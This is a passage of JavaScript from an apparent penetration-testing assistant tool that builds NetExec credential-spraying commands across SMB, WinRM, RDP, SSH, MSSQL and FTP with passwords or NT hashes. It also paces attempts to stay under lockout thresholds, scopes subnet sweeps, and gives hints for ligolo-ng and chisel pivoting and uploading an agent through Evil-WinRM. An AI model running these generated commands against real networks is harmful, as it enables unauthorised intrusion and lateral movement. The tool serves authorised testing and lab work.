        return hp && (hp.indexOf(5985) >= 0 || hp.indexOf(5986) >= 0) && wantProto(ip, 'winrm');
      };
      var hasRdp = function (ip) {
        var hp = _hostOpenPorts(e, ip);
        return hp && hp.indexOf(3389) >= 0 && wantProto(ip, 'rdp');
      };
      var hasMssql = function (ip) {
        var hp = _hostOpenPorts(e, ip);
        return hp && hp.indexOf(1433) >= 0 && wantProto(ip, 'mssql');
      };
      var hasFtp = function (ip) {
        var hp = _hostOpenPorts(e, ip);
        return hp && hp.indexOf(21) >= 0 && wantProto(ip, 'ftp');
      };
      var smbPending = pendingForCred.filter(hasSmb);
      var wmiPending = pendingForCred.filter(hasWmi);
      var winrmPending = pendingForCred.filter(hasWinrm);
      var rdpPending = pendingForCred.filter(hasRdp);
      var mssqlPending = pendingForCred.filter(hasMssql);
      var ftpPending = pendingForCred.filter(hasFtp);
      var sshByPort = {};
      if (pw) {
        pendingForCred.forEach(function (ip) {
          if (!wantProto(ip, 'ssh')) return;
          var hp = _hostOpenPorts(e, ip);
          var sp = _findSshPort(e, ip, hp);
          if (sp > 0) {
            var spk = String(sp);
            (sshByPort[spk] = sshByPort[spk] || []).push(ip);
          }
        });
      }
      var uQ = _shQuote(c.user);
      var isPureLocalOnly = !!(mergedHasLocalHint && !mergedHasNonLocal);
      var isDualLocalAndDom = !!(mergedHasLocalHint && mergedHasNonLocal);
      var isLocalHint = !!(mergedHasLocalHint || !mergedHasDomain || c.inferredDomain);

      var wgIps = [], domIps = [], locIps = [], fallbackDualIps = [];
      smbPending.forEach(function (ip) {
        var ds = _hostDomainStatus(e, ip);
        var isDcHost = !!(ds.isDc || ds.isDcMeta);
        var isLocOnly = localOnlyPendingIps.indexOf(ip) >= 0;
        if (ds.isStandaloneWorkgroup && !mergedCred.domain) {
          wgIps.push(ip);
        } else if (isDcHost) {
          if (!isLocOnly) domIps.push(ip);
        } else if (isLocOnly || (isPureLocalOnly && ds.isAdMember)) {
          locIps.push(ip);
        } else if (isDualLocalAndDom && ds.isAdMember) {
          domIps.push(ip);
          if (localAllowedByIp[ip] !== false) locIps.push(ip);
        } else if (mergedHasDomain && !c.inferredDomain) {
          domIps.push(ip);
        } else if (ds.isAdMember && (isLocalHint && (nt || /^(?:administrator|admin)$/i.test(uBare)))) {
          domIps.push(ip);
          if (localAllowedByIp[ip] !== false) locIps.push(ip);
        } else if (ds.isStandaloneWorkgroup) {
          wgIps.push(ip);
        } else if (!ds.hasAd && !ds.isStandaloneWorkgroup && !mergedCred.domain && !mergedCred.forHost && mergedCred.accountType !== 'local' && pw) {
          fallbackDualIps.push(ip);
        } else if (isLocalHint && nt) {
          if (domainPendingIps.indexOf(ip) >= 0) domIps.push(ip);
          if (!isDcHost && localAllowedByIp[ip] !== false) locIps.push(ip);
        } else {
          domIps.push(ip);
        }
      });

      var isAdHostForSweep = function (ip) {
        var dsH = _hostDomainStatus(e, ip);
        return !!(dsH.hasAd || (!dsH.isStandaloneWorkgroup && mergedHasDomain && localOnlyPendingIps.indexOf(ip) < 0));
      };
      var credHasAdTarget = domIps.some(function (ip) { return _hostDomainStatus(e, ip).hasAd || mergedHasDomain; })
        || pendingForCred.some(function (ip) { return _hostDomainStatus(e, ip).hasAd && localOnlyPendingIps.indexOf(ip) < 0; });
      if (credHasAdTarget) {
        hasAnyAdInSweep = true;
        if (!firstAdDomIp) firstAdDomIp = domIps[0] || pendingForCred.find(function (ip) { return _hostDomainStatus(e, ip).hasAd; }) || '';
      }

      var credIsDomValidated = _isCredValidatedOnAd(mergedCred, uBare);
      var credDomFailCount = (!credIsDomValidated && lockoutThreshold > 0 && credHasAdTarget)
        ? _countFailedDomainAttemptsForCred(uBare)
        : 0;
      var credRemainingBudget = (lockoutThreshold > 0 && !credIsDomValidated && credHasAdTarget)
        ? Math.max(0, lockoutThreshold - 1 - credDomFailCount)
        : 9999;

      var _splitProtoDomLoc = function (ipsList) {
        var pDom = [], pLoc = [];
        (ipsList || []).forEach(function (ip) {
          var ds = _hostDomainStatus(e, ip);
          var isDcP = !!(ds.isDc || ds.isDcMeta);
          if (!isDcP && (localOnlyPendingIps.indexOf(ip) >= 0 || (isPureLocalOnly && ds.isAdMember))) pLoc.push(ip);
          else if (!isDcP && isDualLocalAndDom && ds.isAdMember) { pDom.push(ip); if (localAllowedByIp[ip] !== false) pLoc.push(ip); }
          else pDom.push(ip);
        });
        return { dom: pDom, loc: pLoc };
      };
      var wmiSplit = _splitProtoDomLoc(wmiPending);
      var winrmSplit = _splitProtoDomLoc(winrmPending);
      var rdpSplit = _splitProtoDomLoc(rdpPending);
      var msSplit = _splitProtoDomLoc(mssqlPending);
      var wmiStd = wmiSplit.dom, wmiLoc = wmiSplit.loc;
      var winrmStd = winrmSplit.dom, winrmLoc = winrmSplit.loc;
      var rdpStd = rdpSplit.dom, rdpLoc = rdpSplit.loc;
      var msStd = msSplit.dom, msLoc = msSplit.loc;

      if (lockoutThreshold > 0 && !credIsDomValidated && credHasAdTarget) {
        var adDomAllCount = domIps.length + fallbackDualIps.length;
        var adProtoExtraCount = winrmStd.filter(isAdHostForSweep).length
          + msStd.filter(isAdHostForSweep).length
          + wmiStd.filter(isAdHostForSweep).length
          + rdpStd.filter(isAdHostForSweep).length;
        if (credRemainingBudget <= 0) {
          if (adDomAllCount + adProtoExtraCount > 0 && lockoutPausedCreds.indexOf(c.user) < 0) {
            lockoutPausedCreds.push(c.user);
          }
          domIps = [];
          fallbackDualIps = [];
          wmiStd = wmiStd.filter(function (ip) { return !isAdHostForSweep(ip); });
          winrmStd = winrmStd.filter(function (ip) { return !isAdHostForSweep(ip); });
          rdpStd = rdpStd.filter(function (ip) { return !isAdHostForSweep(ip); });
          msStd = msStd.filter(function (ip) { return !isAdHostForSweep(ip); });
          suppressedProtocolsCount += adDomAllCount + adProtoExtraCount;
        } else {
          // Unvalidated AD credential with remaining budget >= 1: run at most 1 single-host domain check (SMB first)
          if (domIps.length > 0) {
            var prefDomIp = domIps.find(function (ip) { return _hostDomainStatus(e, ip).isDc; })
              || (focusIpForSweep && domIps.indexOf(focusIpForSweep) >= 0 ? focusIpForSweep : '')
              || domIps[0];
            if (domIps.length > 1 || fallbackDualIps.length > 0) suppressedProtocolsCount += (domIps.length - 1) + fallbackDualIps.length;
            domIps = [prefDomIp];
            fallbackDualIps = [];
            suppressedProtocolsCount += adProtoExtraCount;
            wmiStd = wmiStd.filter(function (ip) { return !isAdHostForSweep(ip); });
            winrmStd = winrmStd.filter(function (ip) { return !isAdHostForSweep(ip); });
            rdpStd = rdpStd.filter(function (ip) { return !isAdHostForSweep(ip); });
            msStd = msStd.filter(function (ip) { return !isAdHostForSweep(ip); });
          } else if (fallbackDualIps.length > 0) {
            var prefFbIp = (focusIpForSweep && fallbackDualIps.indexOf(focusIpForSweep) >= 0) ? focusIpForSweep : fallbackDualIps[0];
            fallbackDualIps = [prefFbIp];
            suppressedProtocolsCount += adProtoExtraCount;
            wmiStd = wmiStd.filter(function (ip) { return !isAdHostForSweep(ip); });
            winrmStd = winrmStd.filter(function (ip) { return !isAdHostForSweep(ip); });
            rdpStd = rdpStd.filter(function (ip) { return !isAdHostForSweep(ip); });
            msStd = msStd.filter(function (ip) { return !isAdHostForSweep(ip); });
          } else {
            // No SMB open on AD targets: pick at most 1 non-SMB domain probe (WinRM -> WMI -> MSSQL -> RDP)
            var keptOneNonSmb = false;
            var limitAdList = function (arr) {
              var outL = [];
              arr.forEach(function (ip) {
                if (!isAdHostForSweep(ip)) { outL.push(ip); return; }
                if (!keptOneNonSmb) { outL.push(ip); keptOneNonSmb = true; }
                else suppressedProtocolsCount++;
              });
              return outL;
            };
            winrmStd = limitAdList(winrmStd);
            wmiStd = limitAdList(wmiStd);
            msStd = limitAdList(msStd);
            rdpStd = limitAdList(rdpStd);
          }
        }
      }

      var _nonDcIps = function (ips) {
        return (ips || []).filter(function (ip) {
          var ds = _hostDomainStatus(e, ip);
          return !(ds.isDc || ds.isDcMeta);
        });
      };
      var emitSmbLines = function (authFlag) {
        if (wgIps.length) pushSweepCmd('nxc smb ' + wgIps.join(' ') + ' -u ' + uQ + ' ' + authFlag);
        if (domIps.length) {
          pushSweepCmd('nxc smb ' + domIps.join(' ') + ' -u ' + uQ + ' ' + authFlag, {
            isDomainSmb: domIps.some(function (ip) { return _hostDomainStatus(e, ip).hasAd; }) || mergedHasDomain,
            isValidatedAd: credIsDomValidated
          });
        }
        var nonDcLoc = _nonDcIps(locIps);
        if (nonDcLoc.length) pushSweepCmd('nxc smb ' + nonDcLoc.join(' ') + ' -u ' + uQ + ' ' + authFlag + ' --local-auth');
        if (fallbackDualIps.length) {
          pushSweepCmd('nxc smb ' + fallbackDualIps.join(' ') + ' -u ' + uQ + ' ' + authFlag, {
            isDomainSmb: !!mergedHasDomain,
            isValidatedAd: credIsDomValidated
          });
          var nonDcFallback = _nonDcIps(fallbackDualIps);
          if (nonDcFallback.length) pushSweepCmd('nxc smb ' + nonDcFallback.join(' ') + ' -u ' + uQ + ' ' + authFlag + ' --local-auth');
        }
      };
      var emitSimpleNxcLines = function (proto, stdIps, locList, authFlag) {
        if (stdIps.length) pushSweepCmd('nxc ' + proto + ' ' + stdIps.join(' ') + ' -u ' + uQ + ' ' + authFlag);
        var nonDcLocP = _nonDcIps(locList);
        if (nonDcLocP.length) pushSweepCmd('nxc ' + proto + ' ' + nonDcLocP.join(' ') + ' -u ' + uQ + ' ' + authFlag + ' --local-auth');
      };
      if (pw) {
        var pQ = _shQuote(pw);
        var pwAuth = '-p ' + pQ;
        emitSmbLines(pwAuth);
        emitSimpleNxcLines('wmi', wmiStd, wmiLoc, pwAuth);
        emitSimpleNxcLines('winrm', winrmStd, winrmLoc, pwAuth);
        emitSimpleNxcLines('rdp', rdpStd, rdpLoc, pwAuth);
        Object.keys(sshByPort).forEach(function (sp) {
          var sIps = sshByPort[sp].join(' ');
          pushSweepCmd(sp === '22' ? ('nxc ssh ' + sIps + ' -u ' + uQ + ' ' + pwAuth) : ('nxc ssh ' + sIps + ' --port ' + sp + ' -u ' + uQ + ' ' + pwAuth));
        });
        emitSimpleNxcLines('mssql', msStd, msLoc, pwAuth);
        if (ftpPending.length) pushSweepCmd('nxc ftp ' + ftpPending.join(' ') + ' -u ' + uQ + ' ' + pwAuth);
      } else if (nt) {
        var hQ = _shQuote(nt);
        var ntAuth = '-H ' + hQ;
        emitSmbLines(ntAuth);
        emitSimpleNxcLines('wmi', wmiStd, wmiLoc, ntAuth);
        emitSimpleNxcLines('winrm', winrmStd, winrmLoc, ntAuth);
        emitSimpleNxcLines('rdp', rdpStd, rdpLoc, ntAuth);
        emitSimpleNxcLines('mssql', msStd, msLoc, ntAuth);
      }
    });
    if (!untestedCreds.length) return null;
    if (!cmdObjs.length && !(lockoutThreshold > 0 && lockoutPausedCreds.length > 0)) return null;
    var actualTargetMap = {};
    untestedCreds.forEach(function (uc) {
      (uc.pendingIps || []).forEach(function (pip) {
        if (pip) actualTargetMap[pip] = 1;
      });
    });
    var actualTargetIps = unownedIps.filter(function (ip) { return !!actualTargetMap[ip]; });
    var baseCmdList = cmdObjs.map(function (o) { return o.str; });
    var passPolCmdList = baseCmdList.slice();
    if (hasAnyAdInSweep && !hasPasswordPolicyFact && cmdObjs.length > 0) {
      var ppIdx = cmdObjs.findIndex(function (o) { return o.isDomainSmb && o.isValidatedAd; });
      if (ppIdx < 0) ppIdx = cmdObjs.findIndex(function (o) { return o.isDomainSmb; });
      if (ppIdx >= 0) {
        if (!/\s--pass-pol\b/i.test(passPolCmdList[ppIdx])) {
          passPolCmdList[ppIdx] = passPolCmdList[ppIdx] + ' --pass-pol';
        }
      } else {
        var anyValAdCred = allCreds.find(function (vc) {
          if (!vc || !vc.user || (!vc.password && !_normSweepNtHash(vc.nthash))) return false;
          return _isCredValidatedOnAd(vc, _normBareUser(vc.user));
        });
        if (anyValAdCred && firstAdDomIp) {
          var vPw = String(anyValAdCred.password || '').trim();
          var vNt = _normSweepNtHash(anyValAdCred.nthash);
          var vAuth = vPw ? ('-p ' + _shQuote(vPw)) : ('-H ' + _shQuote(vNt));
          passPolCmdList.unshift('nxc smb ' + firstAdDomIp + ' -u ' + _shQuote(anyValAdCred.user) + ' ' + vAuth + ' --pass-pol');
        }
      }
    }
    var baseCmdStr = baseCmdList.join(' ; ');
    var passPolCmdStr = passPolCmdList.join(' ; ');
    var useAutoPassPol = (opts.autoPassPol === true && !!passPolCmdStr);
    return {
      creds: untestedCreds,
      targetIps: actualTargetIps.length ? actualTargetIps : unownedIps,
      cmdCount: useAutoPassPol ? passPolCmdList.length : baseCmdList.length,
      command: useAutoPassPol ? passPolCmdStr : baseCmdStr,
      passPolCommand: passPolCmdStr,
      canAutoPassPol: !!(passPolCmdStr && passPolCmdStr !== baseCmdStr),
      lockoutThreshold: lockoutThreshold,
      lockoutObservationWindow: lockoutObsWindow,
      lockoutSafeMode: lockoutThreshold > 0,
      lockoutPausedCreds: lockoutPausedCreds,
      lockoutAllPaused: !!(lockoutThreshold > 0 && lockoutPausedCreds.length > 0 && !cmdObjs.length),
      suppressedProtocolsCount: suppressedProtocolsCount
    };
  }

  function inferSweepSubnet(eng, hosts) {
    var prefixes = {}, bestPrefix = '', bestCount = 0;
    (hosts || []).forEach(function (h) {
      var m = /^(\d{1,3}\.\d{1,3}\.\d{1,3})\.\d{1,3}$/.exec(String(h.ip || ''));
      if (m) {
        var pfx = m[1];
        prefixes[pfx] = (prefixes[pfx] || 0) + 1;
        if (prefixes[pfx] > bestCount) {
          bestCount = prefixes[pfx];
          bestPrefix = pfx;
        }
      }
    });
    if (bestCount >= 2 && bestPrefix) return bestPrefix + '.0/24';
    var scopeStr = String((eng && eng.profile && eng.profile.scope) || '');
    var cm = /\b((?:\d{1,3}\.){3}\d{1,3}\/\d{1,2})\b/.exec(scopeStr);
    return cm ? cm[1] : '';
  }

  function computeSweepScope(action, eng, params, fallbackTargetIp) {
    if (!action || !SWEEP_MOVES[action.id]) return null;
    var e = eng || (OBOL.store && OBOL.store.active && OBOL.store.active()) || {};
    var tgts = (e.targets || []).filter(function (t) { return t && (t.ip || t.id); });
    if (!tgts.length) return null;
    if (tgts.length < 2) {
      if (action.id !== 'validate-credential') return null;
      var singleMass = computeMassCredSweep(e);
      if (!singleMass || (singleMass.creds.length <= 1 && (singleMass.cmdCount || 0) < 2)) return null;
    }
    var p = params || e.params || {};
    var credResolved = action.id === 'validate-credential' ? resolveActiveOrUntestedCred(e, p) : null;
    var hosts = tgts.map(function (t) {
      var ip = t.ip || t.id;
      var openPorts = _hostOpenPorts(e, ip);
      var status;
      if (action.id === 'validate-credential') {
        status = _hostCredStatus(e, ip, credResolved.userBare, credResolved.credId, credResolved.credObj);
      } else if (action.id === 'nmap-fast-open-ports') {
        var tFactsNmap = (OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(ip) : null;
        var degNmapVal = (tFactsNmap && tFactsNmap.has && tFactsNmap.has('scan.nmap.degraded'))
          ? ((tFactsNmap.values('scan.nmap.degraded') || [])[0] || {})
          : null;
        var needsDegRescan = !!(degNmapVal && !degNmapVal.quickRecovered);
        var scanned = !needsDegRescan && _hostHasPortScan(e, ip, openPorts);
        var isUnreachedPivotNmap = !scanned && !needsDegRescan && _isUnreachedPivotHost(e, ip);
        var scannedZeroPivot = scanned && !openPorts.length && _isUnreachedPivotHost(e, ip);
        status = scanned
          ? { state: 'scanned', badge: openPorts.length ? (openPorts.length + (openPorts.length === 1 ? ' port' : ' ports')) : (scannedZeroPivot ? '0 ports (pivot)' : '0 ports'), tone: openPorts.length ? 'valid' : 'untested', needsSweep: false }
          : (isUnreachedPivotNmap
            ? { state: 'unscanned', badge: 'Pivot needed', tone: 'untested', needsSweep: false }
            : (needsDegRescan
              ? { state: 'unscanned', badge: openPorts.length ? (openPorts.length + ' ports (rescan)') : '0 ports · RETRY', tone: 'untested', needsSweep: true }
              : { state: 'unscanned', badge: '0 ports', tone: 'untested', needsSweep: true }));
      } else if (action.id === 'nmap-vuln-scripts') {
        var tFactsNse = (OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(ip) : null;
        var hostOwnedNse = !!(tFactsNse && (tFactsNse.has('access.admin') || tFactsNse.has('access.system') || tFactsNse.has('access.root') || tFactsNse.has('objective.root_flag')))
          || evaluateCompletionState(e, ip, tFactsNse, true).complete;
        var hostDoneMap = (OBOL.store && OBOL.store.doneIdsForTarget) ? OBOL.store.doneIdsForTarget(ip, tFactsNse, e) : {};
        var hasNse = !!(tFactsNse && tFactsNse.has('scan.nmap.nse'));
        var hasVuln = !!(tFactsNse && tFactsNse.has('scan.nmap.vuln'));
        var doneBoth = !!(hostOwnedNse || hostDoneMap['nmap-vuln-scripts'] || (hasNse && hasVuln));
        var canSweepNse = !doneBoth && openPorts.length > 0;
        var nseZeroLabel = _isUnreachedPivotHost(e, ip) ? '0 ports (pivot)' : '0 ports';
        var nseBadge = hostOwnedNse ? 'Owned' : (doneBoth
          ? 'Done'
          : ((hasNse || hasVuln)
            ? (hasNse ? 'NSE Done · Vuln Pending' : 'Vuln Done · NSE Pending')
            : (openPorts.length ? (openPorts.length + (openPorts.length === 1 ? ' port' : ' ports')) : nseZeroLabel)));
        status = doneBoth
          ? { state: 'done', badge: nseBadge, tone: 'valid', needsSweep: false }
          : { state: 'pending', badge: nseBadge, tone: 'untested', needsSweep: canSweepNse };
      } else {
        var tFacts = (OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(ip) : null;
        var hostOwnedSw = (action.id === 'nmap-version-scripts' || action.id === 'nmap-udp-top') && (
          !!(tFacts && (tFacts.has('access.admin') || tFacts.has('access.system') || tFacts.has('access.root') || tFacts.has('objective.root_flag')))
          || evaluateCompletionState(e, ip, tFacts, true).complete
        );
        var isUnreachedPivotSw = action.id === 'nmap-udp-top'
          && !!(OBOL.pack && typeof OBOL.pack.isPivotRoutedTarget === 'function' && OBOL.pack.isPivotRoutedTarget(tFacts, e, ip))
          && openPorts.length === 0;
        var prod = action.produces || [];
        var doneOnHost = !!(hostOwnedSw || isUnreachedPivotSw || (tFacts && prod.length > 0 && prod.every(function (k) { return tFacts.has(k); })));
        var canSweepHost = !doneOnHost && (action.id !== 'nmap-version-scripts' || openPorts.length > 0);
        var swBadge = hostOwnedSw ? 'Owned' : (isUnreachedPivotSw ? 'Pivot pending' : (doneOnHost ? 'Done' : (openPorts.length ? (openPorts.length + (openPorts.length === 1 ? ' port' : ' ports')) : 'Pending')));
        status = doneOnHost
          ? { state: 'done', badge: swBadge, tone: 'valid', needsSweep: false }
          : { state: 'pending', badge: swBadge, tone: 'untested', needsSweep: canSweepHost };
      }
      return { ip: ip, hostname: t.hostname || '', openPorts: openPorts, status: status };
    });

    var inferredSubnet = inferSweepSubnet(e, hosts);
    var credKey = credResolved ? (credResolved.userBare + ':' + credResolved.credId) : '';
    var sig = action.id + '|' + credKey + '|' + hosts.map(function (h) { return h.ip + ':' + h.status.state; }).join(',');
    var allIps = hosts.map(function (h) { return h.ip; });
    var pendingIps = hosts.filter(function (h) { return h.status.needsSweep; }).map(function (h) { return h.ip; });
    var activeTgt = (OBOL.store && OBOL.store.activeTarget) ? OBOL.store.activeTarget() : e.activeTarget;
    var singleFocusIp = String(fallbackTargetIp || activeTgt || p.target || allIps[0] || '').trim();

    var defaultTokens;
    if (action.id === 'validate-credential' && activeTgt) {
      defaultTokens = pendingIps.indexOf(activeTgt) >= 0
        ? [activeTgt].concat(pendingIps.filter(function (pip) { return pip !== activeTgt; }))
        : [activeTgt];
    } else if (action.id === 'nmap-version-scripts' || action.id === 'nmap-vuln-scripts' || action.id === 'validate-credential' || !activeTgt) {
      defaultTokens = pendingIps.length ? pendingIps.slice() : (activeTgt ? [singleFocusIp] : allIps.slice());
      if ((action.id === 'nmap-fast-open-ports' || action.id === 'nmap-udp-top') && !activeTgt && defaultTokens.length >= 2 && OBOL.pack && typeof OBOL.pack.isPivotRoutedTarget === 'function') {
        var pivPend = defaultTokens.filter(function (pip) { return OBOL.pack.isPivotRoutedTarget(null, e, pip); });
        var dirPend = defaultTokens.filter(function (pip) { return !OBOL.pack.isPivotRoutedTarget(null, e, pip); });
        if (pivPend.length && dirPend.length) defaultTokens = dirPend;
      }
    } else if ((action.id === 'nmap-fast-open-ports' || action.id === 'nmap-udp-top') && activeTgt) {
      var focusIsPivot = !!(OBOL.pack && typeof OBOL.pack.isPivotRoutedTarget === 'function' && OBOL.pack.isPivotRoutedTarget(null, e, singleFocusIp));
      if (focusIsPivot) {
        var focusCidr = (OBOL.pack && typeof OBOL.pack.resolvePivotSubnet === 'function')
          ? OBOL.pack.resolvePivotSubnet(null, e, singleFocusIp)
          : '';
        var s24Focus = singleFocusIp.split('.').slice(0, 3).join('.');
        var samePivotPending = pendingIps.filter(function (pip) {
          if (pip === singleFocusIp) return true;
          if (focusCidr && OBOL.pack.ipInCidrPrefix && OBOL.pack.ipInCidrPrefix(pip, focusCidr)) return true;
          var s24Cand = String(pip || '').split('.').slice(0, 3).join('.');
          return !!(OBOL.pack.isPivotRoutedTarget(null, e, pip) && s24Focus && s24Focus === s24Cand);
        });
        defaultTokens = samePivotPending.length ? samePivotPending : [singleFocusIp];
      } else {
        defaultTokens = singleFocusIp ? [singleFocusIp] : allIps.slice();
      }
    } else {
      defaultTokens = singleFocusIp ? [singleFocusIp] : allIps.slice();
    }

    var uiMap = (e.ui && e.ui.sweepScopeByAction) || {};
    var saved = uiMap[action.id];
    var selectedTokens = (saved && saved.sig === sig && Array.isArray(saved.tokens) && saved.tokens.length)
      ? saved.tokens.slice()
      : defaultTokens;

    var unionPorts = [], seenPort = {};
    if (selectedTokens.length >= 2) {
      hosts.forEach(function (h) {
        if (selectedTokens.indexOf(h.ip) < 0) return;
        var hPorts = h.openPorts || [];
        var hLow = hPorts.filter(function (pn) { return pn < 49152; });
        var hUse = (hLow.length > 0 && (hPorts.length - hLow.length) >= 3) ? hLow : hPorts;
        hUse.forEach(function (pn) {
          if (!seenPort[pn]) { seenPort[pn] = 1; unionPorts.push(pn); }
        });
      });
      unionPorts.sort(function (a, b) { return a - b; });
    }

    return {
      sig: sig,
      hosts: hosts,
      focusIp: singleFocusIp,
      inferredSubnet: inferredSubnet,
      selectedTokens: selectedTokens,
      targetArg: selectedTokens.join(' '),
      unionPortsStr: unionPorts.length ? unionPorts.join(',') : '',
      activeUserLabel: credResolved && credResolved.user ? credResolved.user : '',
      overrideCredParams: credResolved ? credResolved.overrideParams : null
    };
  }

  function renderSweepScopeBar(action, sweepInfo) {
    if (!sweepInfo || !sweepInfo.hosts || !sweepInfo.hosts.length) return '';
    var isSingleHostBar = sweepInfo.hosts.length < 2;
    var selMap = {};
    (sweepInfo.selectedTokens || []).forEach(function (tok) { selMap[tok] = true; });
    var allIps = sweepInfo.hosts.map(function (h) { return h.ip; });
    var pendingIps = sweepInfo.hosts.filter(function (h) { return h.status && h.status.needsSweep; }).map(function (h) { return h.ip; });
    var credPill = '';
    if (action && action.id === 'validate-credential' && sweepInfo.activeUserLabel) {
      credPill = '<span class="sweep-cred-tag" title="Credential being validated across checked hosts">' + esc(sweepInfo.activeUserLabel) + '</span>';
    }
    var quickBtns = '';
    if (allIps.length >= 2) {
      var allSelected = allIps.every(function (ip) { return !!selMap[ip]; }) && !(sweepInfo.inferredSubnet && selMap[sweepInfo.inferredSubnet]);
      quickBtns += '<button type="button" class="sweep-quick-btn' + (allSelected ? ' is-active' : '') + '" data-sweep-quick="all" title="Check all hosts in scope">All (' + allIps.length + ')</button>';
      if (pendingIps.length > 0 && pendingIps.length < allIps.length) {
        var pendSelected = pendingIps.length === sweepInfo.selectedTokens.length && pendingIps.every(function (ip) { return !!selMap[ip]; });
        var pendLabel = action.id === 'validate-credential' ? ('Untested (' + pendingIps.length + ')') : ('Unscanned (' + pendingIps.length + ')');
        quickBtns += '<button type="button" class="sweep-quick-btn' + (pendSelected ? ' is-active' : '') + '" data-sweep-quick="pending" title="Check only hosts that still need this sweep">' + esc(pendLabel) + '</button>';
      }
    }
    var chipsHtml = isSingleHostBar ? '' : sweepInfo.hosts.map(function (h) {
      var on = !!selMap[h.ip];
      var st = h.status || {};
      var badgeHtml = st.badge ? ('<span class="sweep-chip-badge is-' + esc(st.tone || 'untested') + '">' + esc(st.badge) + '</span>') : '';
      return '<button type="button" class="sweep-chip' + (on ? ' is-on' : '') + '"'
        + ' data-sweep-token="' + esc(h.ip) + '"'
        + ' aria-pressed="' + (on ? 'true' : 'false') + '"'
        + ' title="Toggle ' + esc(h.ip + (h.hostname ? ' (' + h.hostname + ')' : '')) + ' in command target list">'
        + '<span class="sweep-chip-check" aria-hidden="true">' + (on ? '[x]' : '[ ]') + '</span>'
        + '<span class="sweep-chip-ip">' + esc(h.ip) + '</span>'
        + badgeHtml
        + '</button>';
    }).join('');
    if (!isSingleHostBar && sweepInfo.inferredSubnet) {
      var subOn = !!selMap[sweepInfo.inferredSubnet];
      chipsHtml += '<button type="button" class="sweep-chip sweep-chip-subnet' + (subOn ? ' is-on' : '') + '"'
        + ' data-sweep-token="' + esc(sweepInfo.inferredSubnet) + '"'
        + ' data-sweep-subnet="1"'
        + ' aria-pressed="' + (subOn ? 'true' : 'false') + '"'
        + ' title="Sweep entire /24 subnet (' + esc(sweepInfo.inferredSubnet) + ')">'
        + '<span class="sweep-chip-check" aria-hidden="true">' + (subOn ? '[x]' : '[ ]') + '</span>'
        + '<span class="sweep-chip-ip">Subnet ' + esc(sweepInfo.inferredSubnet) + '</span>'
        + '</button>';
    }
    if (isSingleHostBar) return '';
    return '<div class="ns-sweep-bar" role="group" aria-label="Target sweep scope for this move"'
      + ' data-sweep-action="' + esc(action.id) + '"'
      + ' data-sweep-sig="' + U.attr(sweepInfo.sig) + '"'
      + ' data-sweep-all="' + U.attr(allIps.join(',')) + '"'
      + ' data-sweep-pending="' + U.attr((pendingIps.length ? pendingIps : allIps).join(',')) + '">'
      + '<div class="ns-sweep-head">'
      + '<span class="ns-sweep-k">Sweep Scope:</span>'
      + credPill
      + '<div class="ns-sweep-quick">' + quickBtns + '</div>'
      + '</div>'
      + (chipsHtml ? ('<div class="ns-sweep-chips">' + chipsHtml + '</div>') : '')
      + '</div>';
  }

  function fillOptsForTarget(eng, params, targetIp, action, precomputedSweep) {
    var e = eng || (OBOL.store && OBOL.store.active && OBOL.store.active()) || {};
    var ui = e.ui || {};
    var p = params || e.params || {};
    var tIp = String(targetIp || p.target || (e.params && e.params.target) || '').trim();
    var formMap = ui.selectedFormByTarget || {};
    var socksMap = ui.unwrapSocksByTarget || {};
    var sweepInfo = precomputedSweep !== undefined ? precomputedSweep : (action ? computeSweepScope(action, e, p, tIp) : null);
    var extra = undefined;
    var effectiveParams = p;
    if (sweepInfo && sweepInfo.targetArg) {
      extra = { target: sweepInfo.targetArg, _sweepHosts: sweepInfo.hosts };
      if (sweepInfo.unionPortsStr) {
        extra.nmap_ports = sweepInfo.unionPortsStr;
        if (OBOL.command && typeof OBOL.command.buildNmapNseScripts === 'function') {
          extra.nmap_nse_scripts = OBOL.command.buildNmapNseScripts(sweepInfo.unionPortsStr, null);
        }
      }
      if (sweepInfo.overrideCredParams) {
        effectiveParams = Object.assign({}, p, sweepInfo.overrideCredParams);
        Object.assign(extra, sweepInfo.overrideCredParams);
      }
    } else if (action && action.id === 'validate-credential') {
      var credSingle = resolveActiveOrUntestedCred(e, p);
      if (credSingle && credSingle.overrideParams) {
        effectiveParams = Object.assign({}, p, credSingle.overrideParams);
        extra = Object.assign({}, credSingle.overrideParams);
      }
    }
    var actStagePort = (action && action.id && ui.stagingPortByAction && ui.stagingPortByAction[action.id])
      ? String(ui.stagingPortByAction[action.id]).trim()
      : '';
    if (/^\d{1,5}$/.test(actStagePort)) {
      effectiveParams = Object.assign({}, effectiveParams, {
        lhttp_port: actStagePort,
        stage_port: actStagePort,
        _actionStagingPort: actStagePort,
        _stagingHttpPort: true,
        _explicitStagingPort: true
      });
      extra = Object.assign({}, extra || {}, {
        lhttp_port: actStagePort,
        stage_port: actStagePort,
        _actionStagingPort: actStagePort,
        _stagingHttpPort: true,
        _explicitStagingPort: true
      });
    }
    return {
      params: effectiveParams,
      target: (sweepInfo && sweepInfo.targetArg) ? undefined : (tIp || undefined),
      profile: e.profile,
      workspace: OBOL.workspace ? OBOL.workspace.tokens(e) : {},
      unwrapSocks: !!(tIp && socksMap[tIp]),
      selectedFormIdx: (tIp && typeof formMap[tIp] === 'number') ? formMap[tIp] : undefined,
      action: action,
      actionId: action && action.id,
      extra: extra
    };
  }

  function pasteHintForCommand(v, cmdObj, action, dirs) {
    var s = String((v && v.filled) || (cmdObj && cmdObj.run) || '').trim();
    if (!s) return '';
    if (/\bligolo-proxy\b|\bproxy\s+-selfcert\b/i.test(s)) {
      if (action && action.sequence) {
        return 'Paste the ligolo-ng startup banner ("Listening on 0.0.0.0:11601"), or click the Next Step button above to upload and connect the agent.';
      }
      return 'Paste the ligolo-ng startup banner or "Agent joined" session line once the target connects.';
    }
    if (/\bchisel\s+server\b/i.test(s)) {
      if (action && action.sequence) {
        return 'Paste the chisel server "Listening on ..." startup line, or click the Next Step button above to connect the client from the target.';
      }
      return 'Paste the chisel server "Listening on ..." or "session#1: tun: proxy#..." line once connected.';
    }
    if (/^upload\s+.*\bagent\.exe\b/i.test(s)) {
      return 'Run inside your Evil-WinRM session on the target, then paste the "Info: Upload successful!" output back to advance to Step 3.';
    }
    if (/\bagent(?:\.exe)?\b[^\n]*-connect\b/i.test(s)) {
      return 'Paste the "Agent joined." session line from Kali Terminal 1 (or the target prompt return) to advance to Start Tunnel.';
    }
